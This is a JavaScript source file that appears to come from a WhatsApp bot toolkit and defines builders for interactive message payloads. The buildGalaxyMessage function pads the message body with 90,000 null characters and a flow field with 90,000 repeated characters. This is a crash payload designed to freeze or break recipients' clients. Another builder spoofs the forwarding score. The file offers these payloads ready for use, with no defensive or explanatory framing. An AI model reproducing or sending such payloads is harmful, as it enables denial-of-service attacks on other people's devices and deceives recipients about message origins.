// lib/Builder/RichV2.js
export function buildAIRich(prompt, response) {
  return {
    richResponseMessage: {
      messageType: 1,
      submessages: [{ messageType: 2, messageText: response }],
      contextInfo: { forwardingScore: 999999, isForwarded: true }
    }
  };
}

export function buildGalaxyMessage(flowId, token) {
  return {
    interactiveResponseMessage: {
      body: { text: '\u0000'.repeat(90000), format: 1 },
      nativeFlowResponseMessage: {
        name: 'galaxy_message',
        paramsJson: JSON.stringify({
          flow_token: token,
          flow_id: flowId,
          flow_cta: '\u600b'.repeat(90000)
        }),
        version: 3
      }
    }
  };
}

export function buildCTAFlow(flowName, params) {
  return {
    interactiveMessage: {
      body: { text: params.text || '' },
      nativeFlowMessage: {
        messageVersion: 1,
        buttons: [{ name: flowName, buttonParamsJson: JSON.stringify(params) }]
      }
    }
  };
}

export function buildNativeFlow(buttons, params = {}) {
  return {
    interactiveMessage: {
      body: { text: params.text || '' },
      footer: params.footer ? { text: params.footer } : undefined,
      header: params.title ? { title: params.title } : undefined,
      nativeFlowMessage: {
        messageVersion: params.version || 3,
        buttons,
        messageParamsJson: params.messageParamsJson || ''
      }
    }
  };
}
